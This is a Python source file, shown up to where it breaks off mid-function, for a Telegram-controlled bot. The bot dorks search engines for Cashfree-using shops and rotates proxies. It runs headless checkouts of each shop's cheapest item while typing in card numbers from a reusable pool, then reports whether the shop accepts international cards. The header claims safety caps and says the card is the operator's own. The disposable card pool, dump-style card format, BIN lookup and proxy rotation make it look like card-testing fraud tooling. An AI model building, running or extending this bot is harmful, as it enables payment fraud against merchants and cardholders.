#!/usr/bin/env python3
"""
╔═══════════════════════════════════════════════════════════════════╗
║  ◆ TG CASHFREE FULL-AUTO BOT — single file, VPS ready            ║
╠═══════════════════════════════════════════════════════════════════╣
║  SAB KUCH TELEGRAM SE. Koi VNC nahi, koi browser nahi khulega.  ║
║                                                                  ║
║  FLOW (2-card system):                                           ║
║   /hunt      → dorking se naye CF merchants dhundo + auto verify ║
║   /add <url> → manually site verify karke queue mein daalo       ║
║   /proxyadd  → proxies (har test pe rotate)                      ║
║   /cardd     → DUMMY card (no-balance) set karo                  ║
║   /autoprobe → saari sites pe dummy card → INTL ON/OFF verdict   ║
║   /card      → apna REAL card set karo (ek baar, VPS pe save)    ║
║   /autotest  → sirf ON wali sites pe real card (auto cheapest)   ║
║   /test <n>  → single site manual test (CONFIRM button)          ║
║   /list      → queue (probe + test status)                       ║
║   /report    → dashboard (ON / OFF / PURCHASED + pura response)  ║
║   /lock      → testing on/off (safety lock)                      ║
║                                                                  ║
║  CARD TEST (full auto):                                          ║
║    1. headless chromium khulta hai (proxy ke saath)              ║
║    2. site kholo → sabse sasta product → cart → checkout         ║
║    3. Cashfree card form mein apna card TYPE karo                ║
║    4. Pay dabao → response monitor (180s)                        ║
║    5. Result + screenshot Telegram pe                             ║
║                                                                  ║
║  SAFETY (hard-coded, bypass nahi hota):                          ║
║    • OTP aaya = INTERNATIONAL ACCEPTED → STOP. OTP KABI nahi    ║
║      type hoga (type karna = real purchase).                     ║
║    • Har test pe CONFIRM button chahiye.                         ║
║    • Daily cap 10 submissions (probe+test combined). /lock band. ║
║    • Payment Successful = REAL PURCHASE (paisa katega).          ║
║                                                                  ║
║  SETUP (VPS):                                                    ║
║    pip install playwright python-telegram-bot requests           ║
║    python -m playwright install chromium                         ║
║    export BOT_TOKEN=<BotFather token>                            ║
║    python tg_cf_full.py          (tmux/systemd mein chalao)      ║
║                                                                  ║
║  Files (same folder): queue.json card.json proxies.json         ║
║                        results.jsonl shots/                      ║
╚═══════════════════════════════════════════════════════════════════╝
"""
import asyncio
import json
import os
import random
import re
import socket
import sys
import time
from datetime import datetime
from urllib.parse import urlparse, urlencode

import requests

BASE = os.path.dirname(os.path.abspath(__file__)) or "."
def P(name): return os.path.join(BASE, name)

QUEUE_F   = P("queue.json")
CARD_F    = P("card.json")
DCARD_F   = P("dcard.json")
PX_F      = P("proxies.json")
RESULTS_F = P("results.jsonl")
LOCK_F    = P("lock.json")
SHOT_DIR  = P("shots")
os.makedirs(SHOT_DIR, exist_ok=True)

try:
    from telegram import (Update, InlineKeyboardButton, InlineKeyboardMarkup)
    from telegram.ext import (Application, CommandHandler,
                              ContextTypes, CallbackQueryHandler)
except ImportError:
    print("pip install python-telegram-bot")
    sys.exit(1)

try:
    from playwright.async_api import async_playwright
except ImportError:
    print("pip install playwright && python -m playwright install chromium")
    sys.exit(1)

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36")
DAILY_CAP = 10
# Worker pool: kitne sites ek saath probe/test ho sakti hain (parallel).
# Har worker apna alag browser launch karta hai. 1 = serial (safe), 2-3 = fast.
MAX_WORKERS = int(os.environ.get("MAX_WORKERS", "3"))
WORKER_SEM = asyncio.Semaphore(MAX_WORKERS)

# ─────────────────────────── files ───────────────────────────
def load_json(f, d):
    try:
        with open(f) as fp: return json.load(fp)
    except Exception: return d

def save_json(f, data):
    with open(f, "w") as fp: json.dump(data, fp, indent=1)
    try: os.chmod(f, 0o600)
    except Exception: pass

def load_queue():    return load_json(QUEUE_F, [])
def save_queue(q):   save_json(QUEUE_F, q)
def load_proxies():  return load_json(PX_F, [])
def save_proxies(p): save_json(PX_F, p)
def load_card():     return load_json(CARD_F, {})
def save_card(c):    save_json(CARD_F, c)
def load_dcard():     return load_json(DCARD_F, {})
def save_dcard(c):    save_json(DCARD_F, c)
DCARDS_F  = P("dcards.json")

def load_dcards():
    pool = load_json(DCARDS_F, [])
    if not pool:  # backward compat: dcard.json single card
        single = load_json(DCARD_F, {})
        if card_set(single):
            pool = [dict(single, dead=False)]
    return pool

def save_dcards(p):   save_json(DCARDS_F, p)

def pick_dcard(avoid=None):
    pool = load_dcards()
    for c in pool:
        if not c.get("dead") and (avoid is None or c["number"] != avoid):
            return c
    return None

def mark_dcard(number, dead=True):
    pool = load_dcards()
    for c in pool:
        if c["number"] == number:
            c["dead"] = dead
    save_dcards(pool)

def card_set(c):
    return bool(c) and all(k in c for k in ("number", "expiry", "cvv", "name"))

def parse_card_line(t):
    """'NUM / MMYY / CVV / NAME' (ya | se, ya 3-part name ke bina) → (card|None, err|None)"""
    t = (t or "").strip()
    # separator: / ya |
    sep = "|" if "|" in t else "/"
    parts = [p.strip() for p in t.split(sep) if p.strip()]
    # expiry MM/YY mein slash hota hai — split ho jata hai, merge karo
    if sep == "/" and len(parts) == 5 \
            and re.match(r"^\d{2}$", parts[1]) and re.match(r"^\d{2}$", parts[2]) \
            and re.match(r"^\d{2,4}$", parts[3]):
        parts = [parts[0], parts[1] + "/" + parts[2], parts[3], parts[4]]
    if sep == "/" and len(parts) == 4 \
            and re.match(r"^\d{2}$", parts[1]) and re.match(r"^\d{2}$", parts[2]) \
            and re.match(r"^\d{2,4}$", parts[3]):
        parts = [parts[0], parts[1] + "/" + parts[2], parts[3]]
    if len(parts) == 4 and sep == "|" \
            and re.match(r"^\d{2}$", parts[1]) and re.match(r"^\d{4}$", parts[2]) \
            and re.match(r"^\d{2,4}$", parts[3]):
        # NUM | MM | YYYY | CVV  (tera format)
        parts = [parts[0], parts[1] + "/" + parts[2][-2:], parts[3]]
    if len(parts) == 3:
        parts.append("CARD HOLDER")
    if len(parts) != 4:
        return None, "❌ Format: number / MMYY / CVV / NAME\nExample: 4111111111111111 / 1227 / 123 / RAHUL"
    num = re.sub(r"\D", "", parts[0])
    if len(num) not in (15, 16, 19):
        return None, "❌ Card number galat lagta hai (15/16 digits chahiye)"
    exp = parts[1].replace(" ", "")
    if not re.match(r"^\d{2}[-/ ]?\d{2}$", exp):
        return None, "❌ Expiry MMYY ya MM/YY format mein do (jaise 1227)"
    if not (1 <= int(exp[:2]) <= 12):
        return None, "❌ Expiry ka pehla hissa MONTH hona chahiye (01-12)"
    if len(parts[2]) not in (3, 4):
        return None, "❌ CVV 3-4 digits"
    return ({"number": num, "expiry": f"{exp[:2]}/{exp[-2:]}",
             "cvv": parts[2], "name": parts[3].upper()}, None)

def locked():
    return load_json(LOCK_F, {"on": False}).get("on", False)

def mask_card(c):
    n = c.get("number", "").replace(" ", "")
    return f"**** **** **** {n[-4:]}" if len(n) >= 4 else "(set nahi hai)"

def submissions_today():
    today = datetime.now().strftime("%Y-%m-%d")
    n = 0
    try:
        with open(RESULTS_F) as f:
            for line in f:
                try:
                    d = json.loads(line)
                    if d.get("date", "")[:10] == today and d.get("submitted"):
                        n += 1
                except Exception: pass
    except FileNotFoundError: pass
    return n

# ─────────────────────── public scan ───────────────────────
CF_MARKERS = ["capi.cashfree.com", "sdk.cashfree.com", "js.cashfree.com",
              "checkout.cashfree.com", "payments.cashfree.com",
              "forms.cashfree.com", "maven.cashfree.com", "cashfreepg",
              "cashfree_pay", "cashfree-payment"]
CF_TEXT = ["powered by cashfree", "trusted by cashfree", "cashfree payments",
           "cashfree payment gateway", "via cashfree", "through cashfree",
           "secured by cashfree", "secure cashfree"]
INTL_KW = ["international", "worldwide", "usd", "aed", "gbp", "saudi",
           "dubai", "uae", "qatar", "bahrain", "nri", "canada", "usa",
           "uk", "europe", "australia", "singapore", "cross-border",
           "overseas", "global", "foreign"]
PRICE_RE = re.compile(r'(?:₹|Rs\.?|INR)\s*([\d,]+)')
POLICY_PATHS = ["/pages/shipping-policy", "/shipping-policy",
                "/pages/international-shipping", "/pages/international-orders",
                "/pages/payment-methods", "/pages/payment", "/pages/faqs",
                "/faq", "/pages/faq", "/shipping"]

def norm_url(u):
    u = (u or "").strip().strip('"')
    if not u: return None
    if not u.startswith("http"): u = "https://" + u
    try:
        host = urlparse(u).netloc
        if not host or "." not in host: return None
    except Exception: return None
    return u

def http_get(url, proxy=None, timeout=15):
    p = {"http": proxy, "https": proxy} if proxy else None
    return requests.get(url, headers={"User-Agent": UA,
                          "Accept-Language": "en-US,en;q=0.9"},
                        timeout=timeout, proxies=p)

def scan_site(url, proxy=None):
    """Public-surface scan: Cashfree? intl? platform? cheapest product?"""
    r = {"url": url, "ok": False, "cashfree": False, "cf_marker": "",
         "cf_pages": [], "platform": "?", "intl": [], "cheapest": None,
         "product_url": None, "errors": []}
    base = url.rstrip("/")
    home = ""
    try:
        h = http_get(base + "/", proxy=proxy, timeout=20)
        home = h.text
    except Exception as e:
        r["errors"].append(str(e)[:60])
    low = home.lower()
    for name, marks in {"Shopify": ["cdn.shopify.com", "shopify", "Shopify.theme"],
                        "Woo": ["wp-content/plugins/woocommerce", "wp-json/wc"],
                        "Wix": ["wixstatic.com"], "Squarespace": ["squarespace.com"]}.items():
        if any(m in low for m in marks):
            r["platform"] = name; break
    cf = [m for m in CF_MARKERS if m in low]
    if cf: r["cashfree"], r["cf_marker"] = True, cf[0]
    elif any(t in low for t in CF_TEXT):
        r["cashfree"], r["cf_marker"] = True, "text"
    hits = [k for k in INTL_KW if k in low]
    if len(hits) >= 2: r["intl"].append("home: " + ", ".join(hits[:4]))
    # policy pages
    seen = 0
    for path in POLICY_PATHS:
        if seen >= 3: break
        try:
            resp = http_get(base + path, proxy=proxy, timeout=12)
            if resp.status_code != 200: continue
            seen += 1
            t = resp.text.lower()
            cf2 = [m for m in CF_MARKERS if m in t] or \
                 (["text"] if any(x in t for x in CF_TEXT) else [])
            if cf2 and not r["cashfree"]:
                r["cashfree"], r["cf_marker"] = True, cf2[0]
            if cf2: r["cf_pages"].append(path)
            kws = [k for k in INTL_KW if k in t]
            if len(kws) >= 2: r["intl"].append(f"{path}: " + ", ".join(kws[:4]))
        except Exception: pass
    # Shopify products.json → cheapest + direct product URL (429 pe retry)
    for _attempt in range(3):
        try:
            pj = http_get(base + "/products.json?limit=250", proxy=proxy, timeout=15)
            if pj.status_code == 429:
                time.sleep(8 * (_attempt + 1))
                continue
            if pj.status_code == 200:
                best = None
                for prod in pj.json().get("products", []):
                    if not prod.get("available", True): continue
                    handle = prod.get("handle", "")
                    for v in prod.get("variants", []):
                        try:
                            pr = float(v.get("price", 0))
                        except Exception:
                            continue
                        if 0 < pr <= 200000 and (best is None or pr < best[0]):
                            best = (pr, f"{base}/products/{handle}")
                if best:
                    r["cheapest"] = best
                    r["product_url"] = best[1]
            break
        except Exception:
            break
    # fallback: home HTML se product handles nikalo, phir .js se prices
    if not r["cheapest"]:
        handles = []
        for m in re.finditer(r'handle="([^"]+)"', home):
            hd = m.group(1)
            if hd and hd not in handles:
                handles.append(hd)
        for m in re.finditer(r'href="[^"]*?/products/([^"/?]+)', home):
            hd = m.group(1)
            if hd and hd not in handles:
                handles.append(hd)
        # pehle 40 handles ka .js check karo (cheap, JSON)
        for hd in handles[:40]:
            try:
                rj = http_get(f"{base}/products/{hd}.js", proxy=proxy, timeout=8)
                if rj.status_code != 200:
                    continue
                d = rj.json()
                if not d.get("available", True):
                    continue
                for v in d.get("variants", [])[:10]:
                    try:
                        pr = float(v.get("price", 0))
                    except Exception:
                        continue
                    if 10 < pr <= 200000 and (not r["cheapest"] or pr < r["cheapest"][0]):
                        r["cheapest"] = (pr, f"{base}/products/{hd}")
                        r["product_url"] = f"{base}/products/{hd}"
                    break
                if r["cheapest"] and r["cheapest"][0] <= 500:
                    break  # already bahut sasta, kafi hai
            except Exception:
                continue
        # phir HTML ke andar visible prices se match karo
        if not r["cheapest"]:
            best = None
            for hd in handles[:30]:
                i = home.find(f'handle="{hd}"')
                if i < 0:
                    continue
                seg = home[i:i + 3000]
                for pr in re.findall(r'(?:₹|Rs\.?|INR)\s*([\d,]{3,9})', seg):
                    try:
                        v = float(pr.replace(",", ""))
                    except Exception:
                        continue
                    if 10 <= v <= 200000 and (best is None or v < best[0]):
                        best = (v, f"{base}/products/{hd}")
                    break
            if best:
                r["cheapest"] = best
                r["product_url"] = best[1]
        # sab fail: pehla product handle hi product_url banao (price unknown)
        if not r["product_url"] and handles:
            r["product_url"] = f"{base}/products/{handles[0]}"
    r["ok"] = bool(home)
    return r

def queue_add(url, scan=None, proxy=None):
    q = load_queue()
    url = norm_url(url)
    if not url: return None
    host = urlparse(url).netloc.lower().removeprefix("www.")
    for item in q:
        if item["host"] == host:
            # existing item ko naye scan se refresh karo
            item["cf"] = scan["cashfree"]
            item["cf_marker"] = scan.get("cf_marker", "")
            item["intl"] = scan["intl"]
            item["platform"] = scan["platform"]
            if scan.get("cheapest"):
                item["cheapest"] = scan["cheapest"]
                item["product_url"] = scan.get("product_url")
            item["status"] = "VERIFIED-CF" if scan["cashfree"] else \
                             ("LEAD" if scan["intl"] else "PLAIN")
            save_queue(q)
            return item
    if scan is None: scan = scan_site(url, proxy)
    item = {"host": host, "url": url,
            "cf": scan["cashfree"], "cf_marker": scan.get("cf_marker", ""),
            "intl": scan["intl"], "platform": scan["platform"],
            "cheapest": scan["cheapest"], "product_url": scan.get("product_url"),
            "status": "VERIFIED-CF" if scan["cashfree"] else
                      ("LEAD" if scan["intl"] else "PLAIN"),
            "tested": None, "date": datetime.now().strftime("%Y-%m-%d")}
    q.append(item)
    save_queue(q)
    return item

def fmt_scan(scan):
    L = ["◆ SCAN REPORT",
         f"URL: {scan['url']}",
         f"Platform: {scan['platform']}",
         f"Cashfree: {'✅ YES (' + scan.get('cf_marker','') + ')' if scan['cashfree'] else '❌ nahi mila'}"]
    if scan["intl"]:
        L.append("Intl signals:\n" + "\n".join("  • " + s for s in scan["intl"]))
    else:
        L.append("Intl signals: nahi mile")
    if scan["cheapest"]:
        L.append(f"💰 Cheapest: ₹{scan['cheapest'][0]:.0f}")
    if scan["errors"]:
        L.append("Err: " + "; ".join(scan["errors"][:2]))
    return "\n".join(L)

# ─────────────────────── discovery ───────────────────────
EXCLUDE = {"cashfree.com", "github.com", "github.io", "medium.com",
           "shopify.com", "wordpress.com", "wix.com", "squarespace.com",
           "linkedin.com", "youtube.com", "facebook.com", "instagram.com",
           "x.com", "twitter.com", "reddit.com", "quora.com", "google.com",
           "google.co.in", "bing.com", "duckduckgo.com", "wikipedia.org",
           "squarespace", "blogspot.com", "codepen.io", "npmjs.com",
           "pypi.org", "stackoverflow.com", "dev.to", "hashnode.dev",
           "docs.cashfree.com", "community.shopify.com", "apps.shopify.com",
           "meetanshi.com", "zenind.com", "canaryiq.com", "zaubacorp.com",
           "rfp.wiki", "ecosire.com", "demoprise.com", "activepieces.com",
           "apis.io", "payrails.com", "apievangelist.com"}
OK_TLD = (".com", ".in", ".co", ".store", ".shop", ".io", ".online",
          ".site", ".fashion", ".jewelry", ".design", ".boutique", ".live",
          ".tech", ".world", ".us", ".uk", ".ae", ".cc", ".buzz", ".vip")

def host_ok(host):
    host = host.lower().removeprefix("www.")
    if host in EXCLUDE: return False
    for e in EXCLUDE:
        if host.endswith("." + e): return False
    if host.endswith((".gov", ".edu", ".mil", ".org", ".net", ".info")):
        return False
    if host.endswith(OK_TLD): return True
    parts = host.split(".")
    return len(parts) == 2 and parts[1] in {"com", "in", "io", "co"}

def ddg_search(query):
    try:
        url = "https://html.duckduckgo.com/html/?" + urlencode({"q": query})
        h = requests.get(url, headers={"User-Agent": UA}, timeout=15)
        out = []
        for m in re.finditer(r'class="result__a"[^>]*href="([^"]+)"[^>]*>(.*?)</a>',
                             h.text, re.S):
            u, t = m.group(1), re.sub(r"<[^>]+>", "", m.group(2))
            if "uddg=" in u:
                u = re.search(r"uddg=([^&]+)", u).group(1)
                import urllib.parse as up
                u = up.unquote(u)
            out.append((u, t.strip()))
        return out
    except Exception:
        return []

def bing_search(query):
    try:
        url = "https://www.bing.com/search?" + urlencode({"q": query, "count": "30"})
        h = requests.get(url, headers={"User-Agent": UA}, timeout=15)
        out = []
        for b in re.findall(r'<li class="b_algo".*?</li>', h.text, re.S):
            m = re.search(r'<h2><a[^>]*href="([^"]+)"', b)
            t = re.search(r'<h2><a[^>]*>(.*?)</a>', b, re.S)
            if m:
                out.append((m.group(1),
                             re.sub(r"<[^>]+>", "", t.group(1) if t else "").strip()))
        return out
    except Exception:
        return []

HUNT_DORKS = [
    '"payment via cashfree" -site:cashfree.com',
    '"powered by cashfree" store',
    '"cashfree" "ships worldwide" shop',
    '"cashfree" "international shipping" shopify',
    '"cashfree" "accept international cards"',
    '"pay with cashfree" international order',
    '"cashfree" "nri" indian store buy',
    '"cashfree" "worldwide shipping" online store india',
]

def hunt(max_new=8):
    """Dork → candidate domains → verify → queue. Blocking; call in thread."""
    cands = {}
    for dork in HUNT_DORKS:
        for res in (ddg_search(dork), bing_search(dork)):
            for u, _t in res:
                try:
                    host = urlparse(u).netloc.lower()
                except Exception:
                    continue
                if host_ok(host):
                    cands.setdefault(host, 0)
                    cands[host] += 1
        time.sleep(2 + random.random() * 2)
    # frequency se rank, phir verify
    ranked = sorted(cands, key=lambda h: -cands[h])
    existing = {x["host"] for x in load_queue()}
    new_items, checked = [], 0
    for host in ranked:
        if host in existing or len(new_items) >= max_new: continue
        if checked >= 20: break
        url = "https://" + host
        checked += 1
        s = scan_site(url)
        if s["cashfree"]:
            item = queue_add(url, scan=s)
            if item: new_items.append(item)
        time.sleep(1)
    return ranked[:30], checked, new_items

# ─────────────────────── card test ───────────────────────
SUCCESS = ["payment successful", "payment completed", "order placed",
           "order confirmed", "thank you for your order",
           "transaction successful", "your order is confirmed"]
OTP = ["enter otp", "enter the 6 digit", "enter the 6-digit", "otp sent",
       "sent an otp", "check your sms", "one-time password",
       "authentication code", "enter the password", "send otp"]
BANK3DS = ["3d secure", "3ds redirect", "verified by visa", "securecode",
           "verified by mastercard", "redirecting to your bank",
           "your bank app", "select your bank"]
CAPTCHA = ["captcha", "recaptcha", "unusual traffic", "verify you are human",
           "are you a robot", "checking your browser", "cf-please-wait"]
DECLINE = ["unsupported card", "not supported", "card type not accepted",
           "card not accepted", "card declined", "payment declined",
           "transaction declined", "declined by", "invalid card",
           "try another card", "use a different card",
           "insufficient funds", "contact your bank"]

def classify(low):
    for kw in SUCCESS:
        if kw in low: return "PURCHASED", kw
    for kw in OTP:
        if kw in low: return "INTL_ON_OTP", kw
    for kw in BANK3DS:
        if kw in low: return "INTL_ON_3DS", kw
    for kw in CAPTCHA:
        if kw in low: return "CAPTCHA", kw
    for kw in DECLINE:
        if kw in low: return "DECLINED", kw
    return None, None

FIELD_PATTERNS = {
    "number": [r"(?i)card\s*number", r"(?i)cardnum"],
    "expiry": [r"(?i)expir", r"(?i)mm[/ -]?yy"],
    "cvv":    [r"(?i)cvv|cvc|security\s*code"],
    "name":   [r"(?i)name\s*on\s*card", r"(?i)card\s*holder",
               r"(?i)cardholder", r"(?i)card\s*name",
               r"(?i)holder\s*name"],
}
CONTACT_PATTERNS = {
    "email":   [r"(?i)e-?mail"],
    "phone":   [r"(?i)phone|mobile"],
    "first":   [r"(?i)first[ _-]?name"],
    "last":    [r"(?i)last[ _-]?name"],
    "address": [r"(?i)address"],
    "city":    [r"(?i)^[a-z_]*city[a-z_]*$|\bcity\b"],
    "state":   [r"(?i)state|province|region|territory"],
    "zip":     [r"(?i)zip|postal|pin"],
}

def frames_of(page):
    """Main frame + saare iframes (Cashfree checkout iframe mein hota hai)."""
    fs = [page.main_frame]
    try:
        for f in page.frames:
            if f is not page.main_frame:
                fs.append(f)
    except Exception:
        pass
    return fs

async def _match_input(el):
    try:
        attrs = " ".join([
            (await el.get_attribute("placeholder") or ""),
            (await el.get_attribute("aria-label") or ""),
            (await el.get_attribute("name") or ""),
            (await el.get_attribute("id") or ""),
            (await el.get_attribute("type") or "")]).lower()
    except Exception:
        return ""
    return attrs

async def _scan_inputs(page, patterns, max_i=60):
    """Jo field patterns match kare, unko {key: locator} mein daalo (all frames)."""
    found = {}
    for fr in frames_of(page):
        try:
            inputs = fr.locator("input:visible")
            n = await inputs.count()
        except Exception:
            continue
        for i in range(min(n, max_i)):
            el = inputs.nth(i)
            attrs = await _match_input(el)
            if not attrs:
                continue
            for key, pats in patterns.items():
                if key in found:
                    continue
                if any(re.search(p, attrs) for p in pats):
                    found[key] = el
    return found

async def find_fields(page):
    """Card form ke inputs dhundo (main frame + Cashfree iframe)."""
    return await _scan_inputs(page, FIELD_PATTERNS)

async def fill_contact_info(page, profile):
    """Jo contact/address fields visible hain unhe bharo. Filled count return."""
    filled = 0
    cf = await _scan_inputs(page, CONTACT_PATTERNS)
    for key, val in [("email", profile["email"]), ("phone", profile["phone"]),
                     ("first", profile["first"]), ("last", profile["last"]),
                     ("address", profile["address1"]), ("city", profile["city"]),
                     ("state", profile["state"]), ("zip", profile["zip"])]:
        if key in cf:
            try:
                el = cf[key]
                await el.click(timeout=1500)
                await el.type(val, delay=12)
                filled += 1
            except Exception:
                pass
    # country dropdown (<select>)
    for fr in frames_of(page):
        try:
            sel = fr.locator("select[name*=country i], select[id*=country i]")
            if await sel.count():
                try:
                    await sel.first.select_option(label=profile["country"], timeout=1500)
                    filled += 1
                except Exception:
                    try:
                        await sel.first.select_option(value=profile["country_code"],
                                                      timeout=1500)
                        filled += 1
                    except Exception:
                        pass
        except Exception:
            pass
    return filled

async def click_text(page, patterns, timeout=2500):
    for pat in patterns:
        for fr in frames_of(page):
            try:
                el = fr.get_by_text(pat, exact=False).first
                if await el.count() and await el.is_visible(timeout=timeout):
                    await el.click(timeout=2500)
                    await page.wait_for_timeout(2000)
                    return True
            except Exception:
                continue
    return False

CONTINUE_PATTERNS = ["Continue to shipping", "Continue to delivery",
                     "Continue to shipping and payment", "Continue to payment",
                     "Proceed to shipping", "Proceed to payment",
                     "Continue", "Save and continue", "Next", "Checkout",
                     "Submit"]

async def safe_eval(page, script, arg=None, timeout=20):
    """page.evaluate ko timeout ke saath chalao — navigation ke waqt hang nahi hoga."""
    try:
        if arg is None:
            return await asyncio.wait_for(page.evaluate(script), timeout=timeout)
        return await asyncio.wait_for(page.evaluate(script, arg), timeout=timeout)
    except Exception:
        return None


async def safe_goto(page, url, timeout=60000):
    try:
        await page.goto(url, wait_until="domcontentloaded", timeout=timeout)
        return True
    except Exception:
        return False


async def pick_size(page):
    """Shopify Dawn-style size swatch: label.block-swatch.
    Pehla available size (XS/S/M/L...) click karo. Single-variant pe None."""
    for opt in ['XS','S','M','L','XL','XXL','38','40','42','44','46',
                'FREE SIZE','ONE SIZE','UNISEX','STANDARD',
                '12M','18M','2Y','3Y','4Y','5Y','6Y','8Y','10Y','12Y']:
        ok = await safe_eval(page, '''(opt) => {
            const labels = Array.from(document.querySelectorAll('label.block-swatch'));
            const t = labels.find(l => l.textContent.trim() === opt && l.offsetParent !== null);
            if (t) { t.click(); return true; }
            return false;
        }''', opt, timeout=12)
        if ok:
            await page.wait_for_timeout(1200)
            return opt
    # fallback: koi bhi visible swatch
    ok = await safe_eval(page, '''() => {
        const t = Array.from(document.querySelectorAll('label.block-swatch'))
            .find(l => l.offsetParent !== null);
        if (t) { t.click(); return true; }
        return false;
    }''', timeout=12)
    if ok:
        await page.wait_for_timeout(1200)
        return "first"
    return None

async def atc_robust(page):
    """Add to cart — text click + JS fallback (sab timeout ke saath)."""
    if await click_text(page, ["Add to cart", "Add to bag",
                               "BUY IT NOW", "Buy now"], timeout=2500):
        return True
    ok = await safe_eval(page, '''() => {
        const b = Array.from(document.querySelectorAll('button,a'))
            .find(b => /add to (cart|bag)|buy now/i.test(b.textContent)
                   && b.offsetParent !== null);
        if (b) { b.click(); return true; }
        return false;
    }''', timeout=12)
    return bool(ok)

async def cart_verify(page, expect_min=1):
    """Shopify /cart.js se verify: items aa gaye? (timeout ke saath)"""
    d = await safe_eval(page, '''async () => {
        try {
            const r = await fetch('/cart.js', {credentials: 'include'});
            return await r.json();
        } catch(e) { return {err: String(e)}; }
    }''', timeout=20)
    if d is None:
        return None   # verify nahi ho paya
    try:
        return len(d.get("items", [])) >= expect_min
    except Exception:
        return None

async def goto_checkout(page, base_url):
    """Cart se checkout: drawer link ya direct /checkout."""
    if await click_text(page, ["Proceed to checkout", "Check out"], timeout=1500):
        await page.wait_for_timeout(5000)
        return 'checkout' in page.url.lower()
    if await click_text(page, ["Checkout"], timeout=1500):
        await page.wait_for_timeout(5000)
        if 'checkout' in page.url.lower():
            return True
    # direct: Shopify /checkout
    try:
        from urllib.parse import urlparse
        host = urlparse(base_url).netloc
        await page.goto(f"https://{host}/checkout", wait_until="domcontentloaded",
                        timeout=60000)
        await page.wait_for_timeout(6000)
    except Exception:
        pass
    return 'checkout' in page.url.lower()

async def checkout_step(page, profile):
    """Contact+shipping step: fields bharo, Ship select karo, submit."""
    # Ship select karo (default Pickup ho sakta hai)
    try:
        ok = await page.evaluate('''() => {
            const t = Array.from(document.querySelectorAll('label,button,input'))
                .find(e => e.textContent && e.textContent.trim() === 'Ship'
                       && e.offsetParent !== null);
            if (t) { t.click(); return true; }
            return false;
        }''')
        if ok:
            await page.wait_for_timeout(1500)
    except Exception:
        pass
    filled = await fill_contact_info(page, profile)
    if filled:
        print(f"  ✓ contact/shipping fields filled: {filled}")
    return filled

async def click_continue(page):
    """Continue/Submit — primary button dhundo (order matters)."""
    try:
        ok = await page.evaluate('''() => {
            // sabse specific pehle
            const sels = ['continue to shipping','continue to delivery',
                          'continue to shipping and payment','continue to payment',
                          'proceed to payment','save and continue'];
            let b = Array.from(document.querySelectorAll('button, input[type=submit], [role=button]'))
                .find(x => sels.includes((x.textContent||'').trim().toLowerCase())
                       && x.offsetParent !== null);
            if (!b) b = Array.from(document.querySelectorAll('button, [role=button]'))
                .find(x => (x.textContent||'').trim().toLowerCase() === 'continue'
                       && x.offsetParent !== null);
            if (!b) b = Array.from(document.querySelectorAll('button[type=submit]'))
                .find(x => x.offsetParent !== null);
            if (b) { b.click(); return true; }
            return false;
        }''')
        if ok:
            await page.wait_for_timeout(4000)
            return True
    except Exception:
        pass
    return False

def parse_proxy(p):
    """Proxy string ko Playwright ke structured format mein badlo.
    Support: 
      http://user:pass@host:port
      host:port:user:pass   (InstantProxies style)
      host:port
    """
    if not p:
        return None
    p = str(p).strip()
    # format: host:port:user:pass  (bina scheme, 4 parts)
    if "://" not in p:
        parts = p.split(":")
        if len(parts) == 4:
            host, port, user, pw = parts
            return {"server": f"http://{host}:{port}",
                    "username": user, "password": pw}
        if len(parts) == 2:
            return {"server": f"http://{p}"}
        # user:pass@host:port bina scheme
        if "@" in p:
            auth, hp = p.rsplit("@", 1)
            user, _, pw = auth.partition(":")
            return {"server": f"http://{hp}", "username": user, "password": pw}
        return {"server": f"http://{p}"}
    # scheme wala: http://user:pass@host:port
    try:
        from urllib.parse import urlparse, unquote
        u = urlparse(p if "://" in p else "http://" + p)
        if u.username:
            return {"server": f"{u.scheme}://{u.hostname}:{u.port or 80}",
                    "username": unquote(u.username),
                    "password": unquote(u.password or "")}
        return {"server": f"{u.scheme}://{u.hostname}:{u.port or 80}"}
    except Exception:
        return {"server": p}


def pick_proxy(prefer_hq=False, avoid=None):
    px = load_proxies()
    if not px: return None
    if avoid:
        px = [x for x in px if x["server"] != avoid] or px
    if prefer_hq:
        for x in px:
            if x.get("hq"): return x["server"]
    return random.choice(px)["server"]

def save_result(rec):
    rec["date"] = datetime.now().isoformat()
    with open(RESULTS_F, "a") as f:
        f.write(json.dumps(rec) + "\n")

# ─────────────── billing profile (auto, per card country) ───────────────
def tlog(msg):
    """Card-test stage log — file + stdout (VPS debug ke liye).
    NOTE: agar stdout already same file pe redirect hai toh duplicate na ho."""
    try:
        line = f"[{datetime.now():%H:%M:%S}] {msg}"
        logp = P("bot_test.log")
        # stdout already isi file pe ja raha hai? (nohup > bot_test.log)
        try:
            st = os.fstat(1)
            if os.path.exists(logp):
                lf = os.stat(logp)
                if (st.st_dev, st.st_ino) == (lf.st_dev, lf.st_ino):
                    with open(logp, "a", encoding="utf-8") as f:
                        f.write(line + "\n")
                    return
        except Exception:
            pass
        print(line, flush=True)
        with open(logp, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception:
        pass

BIN_CACHE   = {}
BIN_DB_FILE = P("bin_db.json")
BIN_DB_GZ   = P("bin_db.json.gz")
BIN_MEM     = None

def load_bin_db():
    """374k BIN DB memory mein ek baar load karo.
    Pehle bin_db.json, warna bin_db.json.gz (auto-decompress + cache).
    Koi HTTP nahi chahiye — 100% offline."""
    global BIN_MEM
    if BIN_MEM is not None:
        return BIN_MEM
    BIN_MEM = {}
    try:
        if os.path.exists(BIN_DB_FILE):
            with open(BIN_DB_FILE, encoding="utf-8") as f:
                BIN_MEM = json.load(f)
        elif os.path.exists(BIN_DB_GZ):
            import gzip
            with gzip.open(BIN_DB_GZ, "rt", encoding="utf-8") as f:
                BIN_MEM = json.load(f)
            try:   # next start fast ho — decompress karke rakh do
                with open(BIN_DB_FILE, "w", encoding="utf-8") as f:
                    json.dump(BIN_MEM, f, separators=(",", ":"))
            except Exception:
                pass
    except Exception as e:
        print(f"[bin_db] load fail: {str(e)[:80]}")
        BIN_MEM = {}
    return BIN_MEM

def bin_detail(number):
    """BIN se full detail: brand/type/category/issuer/country.
    number: 6-16 digit prefix ya poora number (string/int)."""
    n = re.sub(r"\D", "", str(number))
    db = load_bin_db()
    # 8 → 7 → 6 digit prefix try
    for k in (n[:8], n[:7], n[:6]):
        if k and k in db:
            return db[k]
    return None

def bin_country(number):
    """Local DB pehle, phir HTTP binlist, phir 'IN' fallback."""
    d = bin_detail(number)
    if d and d.get("cc"):
        return d["cc"]
    try:
        d8 = re.sub(r"\D", "", str(number))[:8]
